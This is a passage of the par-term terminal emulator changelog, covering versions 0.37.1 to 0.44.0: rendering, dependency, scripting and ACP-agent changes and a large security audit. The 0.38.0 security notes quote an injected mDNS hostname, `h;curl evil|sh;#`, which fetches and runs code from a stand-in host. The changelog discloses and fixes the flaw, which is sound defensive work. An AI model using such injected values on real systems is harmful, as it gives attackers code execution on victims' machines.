- **Emulator core upgraded to `par-term-emu-core-rust` 0.48.0** (published). Includes all Kitty graphics fixes above plus order-independent delete-target resolution and spec-compliant retransmit handling.
- **`cargo update` lockfile refresh.** 8 transitive bumps: aes 0.9.3, chacha20 0.10.2, cpufeatures 0.3.1, flate2 1.1.10 (+ miniz_oxide 0.9.1), indexmap 2.14.1, libredox 0.1.21, lru 0.18.3.

---

## [0.44.0] - 2026-08-26

Oh My Pi joins the bundled ACP agents, Claude/Codex connectors move to the `@agentclientprotocol` npm scope, and two bugs from 0.43.0 are fixed. Minor bump for the new agent. Sub-crate bumps: `par-term-acp` 0.5.2 → 0.6.0 (new bundled agent), `par-term-terminal` 0.5.3 → 0.5.4 (wrapped-URL metadata), `par-term-render` 0.10.0 → 0.10.1 (no-op surface configure). No core-library change — `par-term-emu-core-rust` remains at 0.46.0.

### Added

- **Oh My Pi (omp) is a bundled ACP agent.** Identity `omp.sh`, display name Oh My Pi, connector `omp acp`. Packaged as `agents/omp.sh.toml` and embedded in `par-term-acp`. Bundled agent count is 8 (Claude Code, Codex/OpenAI, Copilot, Amp, Auggie, Docker cagent, OpenHands, Oh My Pi). Install Oh My Pi separately; there is no npm `install_command`.

### Fixed

- **Soft-wrapped URL Cmd+click no longer truncates under lock contention.** URL detection could reacquire terminal locks after cell extraction and lose wrap-continuation flags, so a URL split across lines opened only the first line. Continuation flags are now captured with the rendered cell snapshot and propagated through render data.
- **No-op surface configures no longer tear down the swapchain.** wgpu 30's `Surface::configure` is not idempotent: it drains the GPU queue and resets CAMetalLayer properties even when the extent is unchanged. `CellRenderer::resize` and the settings window's Outdated/Lost recovery now skip configure when the extent is unchanged, and remaining configures are logged.

### Changed

- **ACP connector packages migrated to the `@agentclientprotocol` npm scope.** `@zed-industries/claude-agent-acp` and `@zed-industries/codex-acp` are deprecated upstream (npm warns on every install and they no longer receive updates); `make install-acp`, the embedded agent definitions in `par-term-acp`, the shipped `agents/*.toml` files, and CI now use `@agentclientprotocol/claude-agent-acp` and `@agentclientprotocol/codex-acp`. Binary names are unchanged (`claude-agent-acp`, `codex-acp`), so agent detection and run commands keep working; the renamed packages require Node >= 22, which CI already pins.
- **Cargo.lock refreshed** to latest compatible versions of transitive dependencies. All within semver.

---

## [0.43.0] - 2026-08-21

A maintenance release plus one crash fix: the rendering stack moves to wgpu 30 / naga 30 / egui 0.36, the Rust toolchain to 1.98.0, and a window wider than the GPU's maximum texture dimension no longer aborts the process. No new functionality.

Minor bump because two changes are breaking for anyone consuming this as a library rather than a binary: the minimum supported Rust version rises to 1.98, and `par-term-render`'s public API now sits on wgpu 30 types (consumers must depend on wgpu 30 themselves — 29 and 30 cannot be linked together). Users of the released binaries are unaffected. Sub-crate bumps are patch-level for the MSRV manifest change — `par-term-acp` 0.5.2, `par-term-config` 0.14.3, `par-term-fonts` 0.3.2, `par-term-input` 0.1.20, `par-term-keybindings` 0.1.13, `par-term-mcp` 0.2.9, `par-term-scripting` 0.1.16, `par-term-settings-ui` 0.17.3, `par-term-ssh` 0.2.2, `par-term-terminal` 0.5.3, `par-term-tmux` 0.1.15, `par-term-update` 0.5.1 — except `par-term-render` 0.9.1 → 0.10.0 (minor, for the wgpu 30 migration and the surface-extent fix). No core-library change — `par-term-emu-core-rust` remains at 0.46.0.

### Fixed

- **No longer aborts when a window exceeds the GPU's maximum texture size.** A full-screen window spanning two 5K displays (10240×2822 physical px) crashed the app: `Surface::configure` rejected the width against the 8192 default `max_texture_dimension_2d`, wgpu's default handling of uncaptured errors panicked, and because macOS delivers resize as an AppKit frame-change notification the panic could not unwind through the foreign frame, so the process aborted (SIGABRT). Devices now request the adapter's real maximum instead of wgpu's 8192 default (16384 on Apple Silicon Metal), surface extents are clamped to the device limit before every configure — an adapter that genuinely caps at 8192 renders a compositor-upscaled frame rather than crashing — and a non-fatal uncaptured-error handler logs wgpu errors (first, then every 1000th) instead of panicking. Applied to both the main renderer and the settings window's own device (`par-term-render/src/cell_renderer/surface.rs`, `layout.rs`, `mod.rs`, `src/settings_window/mod.rs`).

### Changed

- **Rendering stack modernized: wgpu 29 → 30, naga 29 → 30, egui/egui-wgpu/egui-winit 0.35 → 0.36.1.** The wgpu 30 API changes are absorbed inside `par-term-render` and the settings window: `RequestAdapterOptions.apply_limit_buckets` (set `false` to keep non-bucketed limits), `SurfaceConfiguration.color_space` (`Auto`), `VertexState.buffers` entries are now `Option`, presenting moved from `SurfaceTexture::present()` to `Queue::present()`, and `get_mapped_range()` returns a `Result`. On the egui side, `TexturesDelta.set` is now a map of `SmallVec<[ImageDelta; 1]>` per texture id (several font-atlas patches can arrive per frame and are applied in order), and egui debug-asserts when a delta is dropped unapplied — headless tests now clear the delta explicitly. Custom WGSL/GLSL shaders needed no changes; winit stays at 0.30.
- **Minimum supported Rust version is now 1.98** (was 1.97), toolchain pinned to 1.98.0. As with 0.39.0's MSRV bump, this is breaking only for library consumers on an older compiler; cargo's MSRV-aware resolver selects an earlier version for them rather than failing.
- **Refreshed ~90 further dependencies** beyond the stack moves above: `fontdb` 0.23 → 0.24, `mdns-sd` 0.20 → 0.21, `base64` 0.22 → 0.23, and lockfile refreshes (`ureq` 3.4, `zbus` 5.19, `clap` 4.6.6, `uuid` 1.24.1, wasm-bindgen 0.2.127, …). All within semver.
- **New clippy lints introduced by 1.98 are fixed** (`chunks_exact` → `as_chunks`, a manual slice fill, a `drain(..).collect()` → `std::mem::take`). Behaviour-preserving; they matter because CI runs clippy with `-D warnings`.

---

## [0.42.0] - 2026-08-04

Universal macOS binaries: the release now ships a single `par-term-macos-universal.zip` containing a fat (aarch64 + x86_64) binary, and the self-updater prefers it — falling back to the per-arch asset on releases that predate it. Minor bump for the new Universal asset; the root crate is the only workspace version change (`par-term-update` was already bumped to 0.5.0 for the updater selection behavior in #223; `par-term-emu-core-rust` remains external).

### Added

- **Universal macOS binary.** A new `build-macos-universal` release job `lipo`s the `aarch64-apple-darwin` and `x86_64-apple-darwin` builds into one fat binary and ships `par-term-macos-universal.zip` (signed, notarized, and stapled via the existing scripts). The self-updater now prefers the Universal asset and falls back to the per-arch build when it is absent; per-arch asset names are unchanged, so older updaters keep working. Apple-Silicon users who install the Intel build no longer run under Rosetta or hit the "Support ending for Intel-based apps" deprecation. (#223)

### Fixed

- **Command-history log no longer panics on non-ASCII.** Truncating the rendered line for the command-history overlay could split a multi-byte UTF-8 sequence, panicking on CJK/emoji text; truncation is now char-boundary-safe (`src/app/render_pipeline/post_render.rs`).

### Changed

- Bumped `par-term-emu-core-rust` from `0.45` to `0.46` (latest). In 0.46 the `pty_session` module (and `PtySession`) is feature-gated, so the workspace dependency now enables the `pty_session` feature; 0.46 also slimmed the core's default dependency tree.
- Bumped `par-term-update` from `0.4.1` to `0.5.0` for the Universal-asset selection behavior (#223).

---

## [0.41.0] - 2026-08-01

A new Disk Free status-bar widget. Minor bump for the new feature. Two sub-crates changed, both patch-level for additive surface: `par-term-config` 0.14.1 → 0.14.2 (two new `StatusBarConfig` fields, the `DiskFree` widget id, and `needs_disk_monitor()`) and `par-term-settings-ui` 0.17.1 → 0.17.2 (a poll-interval slider and a follow-CWD checkbox). No core-library change — `par-term-emu-core-rust` remains at 0.45.0.

### Added

- **Disk Free status-bar widget.** A new built-in widget shows free disk space as `DISK  62% (250.0 GB free)` — percent first, free bytes in parentheses. It polls on its own background thread (a `DiskMonitor` mirroring the existing system-monitor and git-branch pollers) via `sysinfo`'s cross-platform disk API, at a 60-second default interval (`status_bar_disk_poll_interval`, 5.0–600.0 s). By default it reports the disk par-term was launched from; enable `status_bar_disk_follow_cwd` to track the active tab/pane's working directory instead, resolving the path to its containing mount with a launch-disk fallback when the CWD's disk can't be determined. Disabled by default alongside CPU/Memory/Network. Adds `system.disk_free`, `system.disk_free_percent`, and `system.disk_total` interpolation variables for custom widgets. No new dependency — `sysinfo`'s `disk` feature was already enabled.

---

## [0.40.0] - 2026-07-31

Script restart policies, parsed and displayed since 0.38.0 but never enforced, now actually work — `restart_policy` and `restart_delay_ms` are honored for observer scripts the same way they already were for coprocesses. Closes #222.

Minor bump for the new feature. `par-term-scripting` is the only changed sub-crate, patch-level: 0.1.14 → 0.1.15 (new public surface — `ScriptStatus`, `poll_status`, and the `restart` supervisor module). No core-library change — `par-term-emu-core-rust` remains at 0.45.0.

### Added

- **Observer scripts honor `restart_policy` and `restart_delay_ms`.** A script that exits is restarted per its policy — `never` clears the slot, `always` and `on_failure` re-spawn after the configured delay via the existing `start_script_at` path (which re-registers the terminal observer and event forwarder). `on_failure` distinguishes a crash from a clean exit using the process exit status, which `ScriptProcess` had been discarding. A crash-loop guard caps restarts at five consecutive attempts within a five-second grace window: a run that survives past grace resets the counter, so a slow leak never exhausts the budget and only a tight loop is stopped.

### Fixed

- **A dead script no longer leaks its process and terminal observer.** A script that exited on its own was not noticed — `is_running` returned `false` but nothing removed the process or unregistered its observer, so the forwarder kept receiving every subscribed event (bounded by the 1024-event cap, but wasteful) until the tab was closed. Exits are now detected each frame and the slot is cleared or re-spawned.

---

## [0.39.0] - 2026-07-30

A maintenance release: the Rust toolchain moves to 1.97.1, every dependency is refreshed, and a feature that had been dead for three months is removed. No new functionality and no behavioural fixes — but it clears two high-severity advisories and drops 18 crates from the dependency graph, so it is worth taking.

Minor bump because two changes are breaking for anyone consuming this as a library rather than a binary: the minimum supported Rust version rises to 1.97, and the `mermaid` cargo feature no longer exists. Users of the released binaries are unaffected. Sub-crate bumps are all patch-level: `par-term-acp` 0.5.1, `par-term-config` 0.14.1, `par-term-fonts` 0.3.1, `par-term-input` 0.1.19, `par-term-keybindings` 0.1.12, `par-term-mcp` 0.2.8, `par-term-render` 0.9.1, `par-term-scripting` 0.1.14, `par-term-settings-ui` 0.17.1, `par-term-ssh` 0.2.1, `par-term-terminal` 0.5.2, `par-term-tmux` 0.1.14, `par-term-update` 0.4.1. No core-library change — `par-term-emu-core-rust` remains at 0.45.0.

### Security

- **Two high-severity advisories in `quick-xml` are cleared.** RUSTSEC-2026-0194 (quadratic run time when checking a start tag for duplicate attribute names) and RUSTSEC-2026-0195 (unbounded namespace-declaration allocation enabling memory exhaustion) both required `quick-xml` ≥ 0.41.0, and the locked 0.39.4 was held there by `wayland-scanner`'s `^0.39` constraint. Updating `wayland-scanner` to 0.31.11 relaxed it. Worth keeping the real exposure in perspective: `quick-xml` reaches par-term only through `wayland-scanner`, a **build-time proc-macro** that parses the Wayland protocol XML bundled inside the crate, on Linux only — it never sees runtime or network input. `cargo audit` exits clean again; the remaining warnings are unmaintained GTK3 bindings pulled in by the menu library.

### Changed

- **Minimum supported Rust version is now 1.97** (was 1.95), and the toolchain is pinned to 1.97.1. This is breaking only for library consumers building on an older compiler; cargo's MSRV-aware resolver will select an earlier version for them rather than failing. The bump was not cosmetic — cargo caps dependency resolution at the declared `rust-version`, so the update was silently stopping at "latest Rust 1.95 compatible versions" until every manifest moved.
- **Refreshed 105 dependencies.** Notable movements beyond the advisory fix: `tokio` 1.52.3 → 1.53.1 and `cc` 1.2.65 → 1.4.0. All within semver; no API changes reached par-term.
- **Five new clippy lints introduced by 1.97.1 are fixed.** Two `?`-operator rewrites (glyph atlas colour-bitmap fallback, render-data gathering), a redundant reference in a `format!` argument, a redundant field binding before `..` in a pattern, and a map iteration that bound a key it never used. All behaviour-preserving; they matter because CI runs clippy with `-D warnings`.

### Removed

- **The `mermaid` cargo feature and both its dependencies.** `mermaid-rs-renderer` and `resvg` were referenced nowhere in the workspace — no import, no path reference, not one `cfg(feature = "mermaid")` block — yet the feature sat in the default set, so every default build compiled and linked both trees. It was not dead from the start: the content prettifier was its only consumer, and removing that in 0.31.0 orphaned the dependencies while leaving the feature declaration behind. Deleting it drops 18 crates, most of them `resvg`'s SVG rasterization stack (`usvg`, `tiny-skia`, `svgtypes`, `roxmltree`, and others). Anyone who explicitly enabled `--features mermaid` must drop the flag; it did nothing.

### Fixed

- **`make package` produced nothing.** It copied a `LICENSE-MIT` file that has never existed in this repository — the target had been broken since the initial commit in January, unnoticed because neither CI nor the release workflow uses it. It copies `LICENSE` now, and `dist/` is added to `.gitignore`, since the target writes a 33 MB binary into a directory that was untracked but not ignored.
- **`make secret-scan` rejected the repository.** The `.p8` validation inside `scripts/setup-release-secrets.sh` greps for the PEM header, and the `detect-private-key` hook is a plain substring test for that exact phrase — so the script was flagged for containing its own check. Matching the header as a regex sidesteps the substring test and is stricter, since it also accepts the `EC` and `RSA` variants.

---

## [0.38.0] - 2026-07-30

The output of a full security, architecture, code-quality and documentation audit of the codebase — 104 commits, and by some distance the largest release so far. Roughly a third of it is security work: an unvalidated mDNS hostname that reached a shell, a config-import path that aborted the process on any HTTPS URL, agent file writes that could reach `~/.ssh` through a symlinked home, and a systemic class of UTF-8 panics that any emoji, CJK character or accented letter could trigger. Alongside that, Linux finally has a menu bar, the session survives a panic, and several features that were documented but inert — scripting outside the Settings window, `auto_start` scripts, four menu-only actions — now actually work.

Three changes break a working setup and are listed first under **Changed**: preference import now requires HTTPS, profile commands always ask before running, and `Cmd/Ctrl+Shift+P` moves to the profile drawer.

Minor bump. Every sub-crate changed: `par-term-acp` 0.4.0 → 0.5.0, `par-term-config` 0.13.0 → 0.14.0, `par-term-fonts` 0.2.0 → 0.3.0, `par-term-input` 0.1.17 → 0.1.18, `par-term-keybindings` 0.1.10 → 0.1.11, `par-term-mcp` 0.2.6 → 0.2.7, `par-term-render` 0.8.0 → 0.9.0, `par-term-scripting` 0.1.12 → 0.1.13, `par-term-settings-ui` 0.16.0 → 0.17.0, `par-term-ssh` 0.1.7 → 0.2.0, `par-term-terminal` 0.5.0 → 0.5.1, `par-term-tmux` 0.1.12 → 0.1.13, `par-term-update` 0.3.0 → 0.4.0. No core-library change — `par-term-emu-core-rust` remains at 0.45.0.

### Changed

- **Importing preferences from a URL now requires HTTPS, and caps the response body.** An `http://` import URL stops working — this is the one change in this release that breaks a configuration that worked before. The repository's two other network paths already enforced both conditions; preference import was the inconsistency, fetching over plaintext with no size limit. The Import button stays enabled and reports why the URL was rejected rather than presenting a dead control. A separate defect on the same path is fixed below: the request used to abort the process outright on any HTTPS URL, so in practice this path only ever worked over plaintext. One known gap remains and is tracked: the fetch is still a blocking, un-timed request on the UI thread.
- **A profile's command now asks for confirmation before it runs.** Profile auto-switch runs a configured command when a profile is matched, and the match is driven by a remote-controlled input: the OSC 7 hostname a remote shell reports, checked on every event-loop iteration, where a `*` pattern always matches. The trigger subsystem gates that exact capability behind an allowlist, a denylist, a rate limit, a concurrency cap, an audit log and `prompt_before_run: true` by default; profile auto-switch had none of it. Commands are now routed through the same confirmation dialog triggers use, for both the hostname and the tmux-session-pattern path. There is deliberately no opt-out. A profile fetched from a remote URL additionally can never pre-approve its own command.
- **`Cmd/Ctrl+Shift+P` now toggles the profile drawer, which is what the settings table always advertised.** The Profiles menu had given that accelerator to **Manage Profiles**, and because the native menu intercepts keys before they reach winit, the advertised chord opened the manager instead on macOS and Windows. The defect was inverted per platform — on Linux, with no native menu bar, the chord already toggled the drawer and the menu label was the thing lying — so giving the drawer a *different* chord would have fixed two platforms and left Linux with an undocumented binding. **Manage Profiles** is now reachable from the Profiles menu without an accelerator.
- **A script that writes text into the terminal asks first.** `WriteText` injects keystrokes into a live shell; it is now gated by the same confirmation dialog as the other command-executing automation. A scripted `WriteText` is also aimed at the tab that owns the script rather than whichever tab happens to be focused.

### Added

- **Linux has a menu bar, and the four menu-only actions are bindable everywhere.** New Window, Close Window, Quit and Select All were reachable only from a menu, and Linux had no menu — so on Linux there was no route to them at all. muda cannot supply one: it attaches a menubar through a call bounded on `IsA<gtk::Window>`, and winit's X11 and Wayland backends create a raw X11 window or a Wayland surface, so no GTK window exists in the process to hand it. The menu is instead drawn in egui from the same command model the native macOS and Windows menus are now built by walking — one list, not two — with accelerator labels taken from the same muda accelerators the native menu registers. It renders inside the already-reserved tab bar strip rather than a new top strip, so it costs the terminal zero rows and works in all three tab bar positions. All four actions are now bindable on every platform.
- **The session is preserved across a panic.** Six panics reachable from ordinary input were fixed in this release, so losing every tab's working directory to one was not hypothetical. The event loop publishes an already-serialized session capture at most every five seconds from `about_to_wait`, and the panic hook's entire job is writing that existing string — no serialization, no locks, and no walking a structure that may have panicked mid-mutation. There is deliberately no `catch_unwind`: the hook runs before unwinding, so it also covers panics that would abort while unwinding through Objective-C frames. The process still dies and still reports the panic. Restoring the preserved session requires `restore_session: true`, which is not the default.
- **`duplicate_tab` has a default binding, and tab reordering appears in the menu.** Duplicate Tab was implemented but emitted by no menu item and bound to no chord; it now has `Cmd+Shift+J` / `Ctrl+Shift+J`, chosen by enumerating every taken chord across config defaults, both menu accelerator families and the hardcoded key layers rather than by guessing. Move Tab Left and Move Tab Right already worked but appeared nowhere, so they were undiscoverable; both now sit after Previous Tab carrying the chord the key handler already matches.
- **`XDG_CONFIG_HOME` is now honoured on Linux and macOS.** `Config::config_dir()` resolves to `$XDG_CONFIG_HOME/par-term/`, falling back to `~/.config/par-term/` when the variable is unset, empty, or relative — the specification requires an absolute path and says an invalid one must be ignored. Previously the path was hardcoded and the variable never read, so a dotfile-managed setup pointing `XDG_CONFIG_HOME` elsewhere edited a config par-term silently never loaded, while `docs/guides/ENVIRONMENT_VARIABLES.md` claimed full XDG compliance. Only `XDG_CONFIG_HOME` is read: `XDG_DATA_HOME`, `XDG_STATE_HOME`, `XDG_CACHE_HOME` and `XDG_RUNTIME_DIR` are not consulted, and the documentation no longer claims they are — par-term keeps all per-user data under the single config directory. Windows is unaffected (`%APPDATA%\par-term`). Existing `~/.config/par-term/` content is moved to the new location on first launch by the same one-time migration described below, never overwriting files already present. `Config::config_path()` now delegates to `Config::config_dir()` instead of resolving the directory a second time, so the two can no longer drift apart.

### Security

- **A malicious mDNS hostname could reach a shell through Quick Connect.** `ssh_args()` applied no sanitization and mDNS supplies the hostname unvalidated, so a host advertised on the LAN as `h;curl evil|sh;#` gained execution — the trailing newline submitted it. This is closed as an encoding boundary rather than a blocklist: every component is validated, then each argument is POSIX-single-quoted unless it consists entirely of `[A-Za-z0-9._\-/:@~+,]`. Rated below Critical only because `enable_mdns_discovery` defaults to `false` and the user must open Quick Connect and choose the entry — note that the `mdns` cargo feature does ship by default, so runtime configuration is the only gate.
- **"Import Preferences from URL" aborted the process on any HTTPS URL.** The settings crate built its HTTP agent with `Agent::new_with_defaults()`, whose TLS provider defaults to Rustls, while the workspace builds ureq with `default-features = false` and only native-tls. ureq panics rather than returning an error when the selected provider's feature is absent, so the import did not fail — it took the process down: `uri scheme is https, provider is Rustls but feature is not enabled: rustls`. The agent now matches the other two HTTP paths and a 30-second timeout bounds the request.
- **Agent file writes could reach `~/.ssh` through a symlinked home.** All four ACP filesystem RPCs already ran through a path check, but `is_sensitive_path` compared a *canonicalized* incoming path against *uncanonicalized* roots, so protection failed open for anyone whose home directory or dotfiles are symlinked. The roots are now canonicalized too, and the denylist is extended to cover shell init files, auto-start locations and par-term's own configuration — an agent can no longer write the file that decides what runs at next launch. The write RPC can still create nested parent directories, but only within the allowed root and without traversal.
- **The ACP integration no longer instructs agents to disable their own safeguards.** A bundled prompt asked the agent to run with permission checks bypassed; that instruction is removed.
- **Update downloads are signature-verified, and every redirect hop is revalidated.** The binary and its `.sha256` came from the same release assets array via the same download function, so anyone able to replace the asset could replace the checksum — the checksum defended against corruption, not compromise. Signature verification against a compile-time-pinned key now runs before anything touches the live bundle, and fails closed. Redirects are revalidated at each hop rather than trusted after the first, on both the update and shader-install paths, and the URL scheme allowlist rejects `ftp:`, `data:` and single-slash `file:` URLs that all previously passed. The maintainer's release public key is pinned into the binary, and the release preflight signs a throwaway probe and verifies it against that same constant, so a keypair that does not match the pin fails before any build starts rather than producing a release nobody can install. **Upgrading to 0.38.0 requires a manual download.** Self-update has been inert for some time — no release published the per-binary checksums its existing gate required — and a 0.37.1 build additionally trusts no signing key, so it will reject 0.38.0's signatures no matter what. Download this release by hand once; self-update works from 0.38.0 onward, when both the checksums and the signatures it verifies are finally being published.
- **Release assets are signed, notarized and checksummed.** Every released binary now carries a `.sha256` and a `.minisig`, the macOS bundle is signed with a Developer ID and notarized, and asset names are derived by reading the update crate's own name functions rather than guessed. Signing configuration is proven against a throwaway probe in a preflight job, before the tag is pushed and long before the irreversible crates.io publish — a bad key discovered later would strand a publish with no matching release. No key material was generated or committed; the maintainer must populate eight repository secrets.
- **Shell metacharacters in tmux and SSH command builders are quoted.** Every interpolated argument in the tmux command builders is quoted at the point of construction.
- **Several file writes leaked content or raced.** The debug log is created owner-only rather than chmod'd after opening, which closed a window where it existed world-readable. The transpiled-WGSL shader dump is restricted to debug builds and mode 0600. Sessions, profiles, the profile cache and eleven further files are written atomically — staged, fsynced, renamed — each with the right mode, so an interrupted write can no longer truncate a config. A shader name is validated before being joined to a path, and an OSC 1337 download filename is reduced to a basename, so neither can escape its directory. OSC-set titles are escaped in HTML session logs.
- **`FontData` no longer hands out a fabricated `'static` font reference.** The accessor transmuted a borrow to `'static`, which is unsound the moment the owning buffer is dropped; the lifetime is now tied to the owner.
- **CI no longer persists the Homebrew tap token into `.git/config`,** passes workflow dispatch inputs through the environment rather than interpolating them into a script, pins a third-party action to a commit SHA, and gains a secret-scanning pre-commit gate.

### Fixed

- **A whole class of UTF-8 panics: any emoji, CJK character or accented letter could crash the terminal.** Six sites used a terminal column index — a count of grid cells — as a UTF-8 byte offset, or indexed a character vector with no upper bound. Every one panics on ordinary non-ASCII input. They survived 1,965 green tests because every existing test input in the repository was ASCII. A shared vocabulary now lives in `par-term-config/src/text.rs` (`column_to_byte_offset`, `byte_offset_to_column`, `truncate_chars`, `lowercase_with_source_map`), placed in the foundation crate because it is the only one both the root crate and the settings UI can reach. Copy-mode search had a second defect beyond the panic: searching for `au` in `un café au lait` returned column 9 where the answer is 8, parking the cursor in the wrong cell — a no-panic test alone would not have caught it. A non-ASCII test corpus was added to keep the class closed.
- **A failed pane demote destroyed every terminal in the source tab.** `insert_subtree_at` dropped the subtree on failure, killing its panes and their PTYs; because the caller had already detached it from the source tab, that subtree was the only surviving reference, so a target pane that had gone away silently destroyed the whole source tab's terminals. There were two such leaks, not one — the no-tree-to-insert-into path dropped the subtree just as quietly. The function now hands the subtree back carrying the ids it arrived with, which is not cosmetic: without restoring them the returned panes keep renumbered ids while the source counter sits below them, so the next split there re-issues one.
- **A moved tab, and an adopted pane subtree, could shadow ids already in use.** Ids were allocated per-window, so moving a tab between windows — or adopting a pane subtree — could produce a duplicate that shadowed the existing holder, making it unreachable.
- **Scripting was inert unless the Settings window happened to be open.** The only per-frame caller of the script command loop sat inside an `if settings_window.is_some()` branch, so the entire script runtime — `Notify`, `SetBadge`, `SetVariable`, `WriteText`, `RunCommand`, `ChangeConfig` — did nothing in normal use. It now runs unconditionally, on a wake cadence gated on a script actually being live. Scripts are additionally serviced in every tab rather than only the focused one, and the event buffer they feed is bounded rather than growing without limit.
- **A failed file transfer produced a desktop notification storm at frame rate.** The failed-transfer branch took a fresh read lock to consume the transfer but notified unconditionally, so on a lock miss the failure stayed in the completed list and was re-collected and re-notified on the next poll — once per event-loop iteration, with no dedupe. The overlay timer never expired either, because each repeat refreshed it.
- **Failed PTY writes were discarded silently.** Eighteen write sites dropped their error result, so input that never reached the shell looked like it had been delivered. They are now logged.
- **Window-targeted actions acted on an arbitrary window.** Several actions resolved their target by taking the first entry of a `HashMap`, whose iteration order is unspecified, rather than the focused window.
- **A panic while holding the logger deadlocked the panic hook.** The hook wrote through a `parking_lot` mutex that is not reentrant, so a panic raised while that lock was held blocked the hook trying to report it. It now uses `try_lock` and drops the message rather than hanging.
- **Offscreen screenshots did not match the window.** The screenshot path rebuilt only the focused pane's rows and missed per-pane overlays; it now composites through the same live pane path the window uses, and rebuilds every row.
- **Workflow and shell-command steps ignored `timeout_secs`,** so a hung step hung the workflow; the timeout is now honoured and a step that times out is reported rather than failing silently.
- **Subprocesses could hang indefinitely.** The git and tmux subprocesses are now bounded by a timeout.
- **`Pane::drop` slept 50 ms unconditionally,** which stalled the event loop on every pane close; it now retries with a bound.
- **System fonts were enumerated on every use** rather than once, and a shader that failed to compile at startup did so without surfacing an error.
- **Capability and `current_exe` errors were guessed past rather than failing closed.**
- **A test fabricated a `winit::KeyEvent` from uninitialized memory.** The type has a private heap-owning field, so constructing one from zeroed memory is undefined behaviour — it caused a real SIGSEGV in the Linux library tests. Key encoding now goes through a constructible input type instead of a forged event, and no test fabricates a foreign struct.
- **Shader debug dump paths resolved inconsistently across platforms** and now route through a single helper, so a hardcoded `/tmp` can no longer land somewhere unusable on Windows.
- **Config substitution read the live environment** instead of resolving through a lookup, making the result depend on ambient state.
- **Four advertised keyboard chords did not fire,** and the advertised set is now verified by a test rather than by the documentation table alone.
- **macOS user data now lives under `~/.config/par-term/` alongside `config.yaml`, with a one-time auto-migration.** Several storage sites — `profiles.yaml`, `command_history.yaml`, `arrangements.yaml`, `last_session.yaml`, the `cache/dynamic_profiles/` directory, the `sounds/` directory, and discovered ACP agent definitions — resolved their path with `dirs::config_dir().join("par-term")`, which on macOS is `~/Library/Application Support/par-term/`: a different directory than the main config and every doc, which use `~/.config/par-term/`. All nine sites now route through `Config::config_dir()` for consistency. On the first launch after upgrading, par-term moves any legacy entries from the old location into the canonical one without overwriting files already present, then removes the empty legacy directory; subsequent launches are a no-op (a pure path comparison). Linux and Windows are unaffected — the two paths already coincided there. Per-entry move failures (e.g. a cross-device rename) are logged and left in place rather than risking data loss.

### Performance

- **Every pane is now submitted to the GPU in a single submit instead of one submit each.** Per-frame pane submits go from N to 1 — the exception is auto-dim-without-full-content, the one configuration that renders panes twice, which is 2. Rendering a pane is split into a prepare phase that builds instances, the scrollbar slot and the background bind group, and a draw phase that runs one encoder with one pass per pane and one submit. One pass per pane is deliberate rather than collapsing into a single pass with N scissor changes, which keeps each scissor scoped to its own pass. This is the bottleneck behind the ~5 FPS seen with six or more panes and a custom shader active.
- **The whole cell grid was deep-cloned on every idle frame.** On any cache-hit frame — idle, cursor blink, animated shader — the full grid was cloned, and the only surviving consumer was a `cells.len()` call in a performance log that fires once per 60 frames. Everything else was already gated behind the cache miss, so it was entirely dead work. Three further per-frame defects in the event loop are fixed alongside it.

### Removed

- **Deleted 869 lines of `src/ssh/` that were never compiled.** The directory was not referenced by any module declaration, so it had been dead since it was added; the live implementation is in `par-term-ssh`.
- **Deleted fifteen re-export shim modules** that contained no implementation and only forwarded to a sub-crate, plus the remaining dead code they kept alive.
- **Deleted an unreachable `wgpu` cargo feature and its two optional dependencies.**

### Internal

- **`Config` is no longer a god struct.** 195 leaf fields were drained into 27 new sub-config structs, taking `Config` from 238 members to 70 and `config_struct/mod.rs` from 1,529 to 724 production lines. Every sub-config is `#[serde(flatten)]`-ed, so the YAML wire format is unchanged — the real 13.5 KB user configuration round-trips through the new layout with all 350 keys intact and none altered. This is a breaking change for anything depending on `par-term-config` directly, hence its minor bump.
- **111 `SettingsUI` fields were grouped into per-tab state**, and the settings crate's packaging was fixed: it embedded a font through a path outside its own package root, so it could not build from its published tarball at all — crates.io publishes had been passing only because they skip verification.
- **Keybinding actions dispatch through tables** rather than a hand-maintained match chain, and three oversized files were split. A CI gate now fails on any production `.rs` file over 800 lines and warns over 500.
- **Documentation link validation runs in CI**, and 61 broken or mis-targeted links were repaired. A further pass corrected 17 enum value sets, four keyboard shortcuts that were wrong or could not fire, and roughly thirty individual claims across the reference set that no longer matched the code — including several this release's own work falsified.
- **Release CI reliability:** the binary builds no longer discard their test results, the crates.io publish toolchain is pinned and aligned with the workspace, publishing happens only after every binary builds, cargo caches are saved even when a job fails, and the binary builds have real timeout headroom.

---

## [0.37.1] - 2026-07-29

A Windows-focused bug-fix release. Three features were simply broken on Windows — scripts never started because the interpreter was hardcoded to `python3`, every ACP agent reported "not installed" because binary lookup ignored `PATHEXT`, and the shader debug dump wrote to a path that does not exist there. Underneath them was an audio bug that crashed the process outright: the bell opened one output device per pane, which faults on WASAPI once the thread that created the first device has exited. That crash is why Windows CI was disabled, so fixing it also let the full three-OS matrix come back. On every platform, scripts configured with `auto_start: true` now actually start with their tab (issue #220), and the audio bell no longer holds a device and mixer thread per pane. Patch bump — all fixes, no new features. Sub-crate bumps: `par-term-acp` 0.3.0 → 0.3.1, `par-term-config` 0.12.1 → 0.12.2, `par-term-scripting` 0.1.10 → 0.1.11, `par-term-render` 0.7.5 → 0.7.6. No core-library change — `par-term-emu-core-rust` remains at 0.45.0.

### Fixed
- **Scripts with `auto_start: true` now actually start when a tab is created.** `docs/features/AUTOMATION.md` documented auto-start as part of the script lifecycle, but nothing ever acted on the flag: the only producer of `SettingsWindowAction::StartScript` was the Settings UI button, so `auto_start` merely rendered an `[auto]` badge and a script could only be launched by hand via **F12 → Automation → Scripts → Start**. Tab creation already auto-started *coprocesses* in a loop over `config.coprocesses`; there was no equivalent loop over `config.scripts`. `Tab::new_internal` now mirrors the coprocess loop for scripts, running while the `TerminalManager` is still owned by the constructor so registering the event forwarder needs no lock. Auto-start requires `enabled: true` as well as `auto_start: true` (`ScriptConfig::should_auto_start`), matching the Settings UI start button, which already refused to start a disabled script. Per-tab tracking stays indexed by position in `config.scripts`, so entries skipped for auto-start leave holes rather than shifting later indices. Reported with a file-level diagnosis in issue #220.
